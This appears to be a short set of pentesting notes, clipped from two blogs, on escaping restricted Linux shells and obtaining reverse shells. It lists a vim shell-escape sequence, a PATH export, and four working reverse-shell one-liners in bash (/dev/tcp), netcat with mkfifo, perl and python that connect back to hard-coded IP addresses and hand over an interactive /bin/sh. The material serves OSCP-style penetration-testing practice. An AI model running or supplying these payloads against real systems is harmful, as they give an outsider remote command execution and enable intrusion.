:set shell=/bin/bash
Next, type and execute:
:shell

From <https://pen-testing.sans.org/blog/2012/06/06/escaping-restricted-linux-shells> 




**export path=/bin:/usr/bin:/usr/local/bin:/sbin:/usr/sbin**

**Use VIM and set fileformat=unix to resolve /bin/sh^M: bad interpreter error.**

**------------------------------------------------------------**

* bash -i >& /dev/tcp/10.11.0.102/8080 0>&1

* rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f
 
* perl -e 'use Socket;$i="10.11.0.102";$p=8080;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

* python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.11.0.102",80));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'


* Note: always check for nc, nc.traditional or netcat, or ncat with the full path if plain nc doesn't work!

From <http://hackingandsecurity.blogspot.sg/2017/09/oscp-shells.html?view=magazine> 